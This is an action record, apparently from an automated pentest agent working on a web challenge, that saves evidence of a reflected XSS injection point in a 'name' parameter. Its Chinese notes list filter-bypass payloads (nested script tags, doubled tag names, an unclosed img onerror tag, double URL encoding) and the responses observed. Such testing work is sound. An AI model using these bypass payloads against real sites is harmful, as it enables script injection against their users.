# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"GET /page?name=%3C%3Cscript%3Escript%3Ealert('XSS')%3C%3C/script%3E/script%3E","evidence_content":"name 参数反射型 XSS 绕过成立（do_http_request 一手观测）：\n- `\u003c\u003cscript\u003escript\u003ealert('XSS')\u003c\u003c/script\u003e/script\u003e` → 200，935 字节，正文回显 `script\u003ealert('XSS')/script\u003e`（双层尖括号绕过单次标签剥离，未被 HTML 实体编码）。\n- `\u003cscrscriptipt\u003ealert('XSS')\u003c/scrscriptipt\u003e` → 200，920 字节，回显 `alert('XSS')`（嵌套标签名被剥离）。\n- `\u003cimg/src=x/onerror=alert('XSS')//` → 200，941 字节，完整原样回显 `\u003cimg/src=x/onerror=alert('XSS')//`（未闭合标签因不以 `\u003e` 结束后被剥离）。\n- 双写 `%253Cscript%253Ealert('XSS')%253C/script%253E` → 200，945 字节，回显 `%3Cscript%3Ealert('XSS')%3C/script%3E`，未再解码。\n结论：/page?name= 为反射型 XSS 注入点，服务端仅对闭合 HTML 标签做剥离、不做实体编码；XSS 字符串以未编码形式进入响应 HTML 文本节点。注入点已确认，可用于后续浏览器执行验证。","evidence_id":"xss_injection_point","identifier":"save_bypass_evidence","tool_call_id":"call_00_1l7q42euyvn0m8yp1pmb8n4x","tool_name":"do_http_request"}
```

